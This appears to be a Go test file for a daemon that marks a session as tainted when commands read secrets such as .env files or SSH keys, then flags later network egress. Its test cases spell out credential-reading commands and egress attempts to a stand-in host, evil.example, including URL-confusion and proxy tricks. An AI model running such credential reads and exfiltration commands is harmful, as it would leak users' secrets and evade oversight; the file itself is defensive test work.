package daemon

import "testing"

// taints reports whether running first makes a later curl ask.
func taints(t *testing.T, first string) bool {
	t.Helper()
	e, _ := newTaintEngine(t, false)
	e.Decide(bash("s1", first))
	return e.Decide(bash("s1", "curl https://example.com")).Rule == "session-taint"
}

func TestTaint_TextThatLooksLikeASecretPathIsNotARead(t *testing.T) {
	for _, cmd := range []string{
		"grep -o '\"/v1/[^\"]*' main.go",
		`grep -rn "\.env" src`,
		"grep -A 3 -n .env README.md",
		"rg id_rsa docs",
		"curl -s localhost:3000 | grep -o 'href=\"/x/[^\"]*'",
		`echo '{"file_path":"/home/testuser/.ssh/id_ed25519"}'`,
		"jq '.env' package.json",
		"ls ~/.ssh", "ls -la .env.local", "test -f .env", "find . -name '.env*'", "stat ~/.aws/credentials",
	} {
		if taints(t, cmd) {
			t.Errorf("%q should not count as reading a secret", cmd)
		}
	}
}

func TestTaint_RealSecretReadsStillCount(t *testing.T) {
	for _, cmd := range []string{
		"cat .env", "grep KEY .env", "grep -e KEY .env", "grep -f .env notes.txt", "grep --regexp=KEY .env", "grep -A 3 KEY .env",
		"grep .env .env", "rg --files-with-matches KEY .env", "grep -r KEY ~/.ssh", "jq . ~/.docker/config.json",
		"sed -n p .env", "awk '{print}' .env", "sed 'r /home/testuser/.ssh/id_rsa' notes.txt",
		`awk 'BEGIN{while((getline l < "/home/testuser/.ssh/id_rsa")>0) print l}'`,
		`echo "$(cat .env)"`, `echo "$(<~/.ssh/id_rsa)"`, "echo ~/.ssh/id_rsa | xargs cat", "echo 'cat ~/.ssh/id_rsa' | sh",
		"ls .env | xargs cat", "find . -name .env | xargs cat", "find . -name .env -exec cat {} +", "cat $(ls .env)",
		"ls ~/.ssh && cat ~/.ssh/id_rsa", "cp .env /tmp/x", "source .env", "base64 < .env",
		"ls .env | while read f; do cat $f; done", "tar czf x.tgz ~/.ssh",
	} {
		if !taints(t, cmd) {
			t.Errorf("%q reads a secret and should taint the session", cmd)
		}
	}
}

func TestTaint_EgressReadsAndLocalhost(t *testing.T) {
	cases := map[string]bool{ // command → sends data off the machine
		"gh pr view 12": false, "gh pr checks 12 -R a/b": false, "gh -R a/b run list": false, "gh api repos/a/b/pulls --jq .[]": false,
		"gh api -X GET repos/a/b": false, "gh issue view 3 --json body": false, "gh release download v1": false,
		"gh pr view $n --json title": false, "gh pr view https://github.com/a/b/pull/1": false, "gh pr view 1 -R evil.example/a/b": true,
		"gh pr view https://evil.example/a/b/pull/1": true, "gh api $URL": true, "gh $CMD": true, "gh pr $CMD 1": true,
		"gh pr create -t x -b y": true, "gh issue comment 3 -b x": true, "gh gist create notes.txt": true, "gh api repos/a/b/issues -f title=x": true,
		"gh api -X POST repos/a/b": true, "gh api --input f repos/a/b": true, "gh api graphql -f query=x": true, "gh api repos/a/b -F body=@x": true,
		"gh api --hostname evil.example /x": true, `gh api "repos/$(cat x)"`: true, "gh secret set X": true, "gh pr view 1 && gh pr merge 1": true,

		"curl http://localhost:8080/health": false, "curl -s -X POST -d @body.json http://127.0.0.1:3000/x": false,
		"curl -sm 5 -o /dev/null -w '%{http_code}' localhost:3000": false, "curl 'http://[::1]:80/'": false,
		"curl http://localhost@evil.example/": true, "curl localhost:3000 https://evil.example": true, "curl -x http://evil.example http://localhost": true,
		"curl --connect-to ::evil.example: http://localhost": true, "curl -sL http://localhost:3000": true, "curl http://localhost.evil.example": true,
		"curl -K cfg http://localhost": true, "curl http://$HOST/": true, "curl -d @x --url https://evil.example http://localhost": true,
		"curl": true, "wget http://localhost": true, "git push": true,
	}
	for cmd, want := range cases {
		e, _ := newTaintEngine(t, false)
		e.Decide(readFile("s1", taintHome+"/proj/.env"))
		if got := e.Decide(bash("s1", cmd)).Rule == "session-taint"; got != want {
			t.Errorf("%q counted as egress = %v, want %v", cmd, got, want)
		}
	}
}
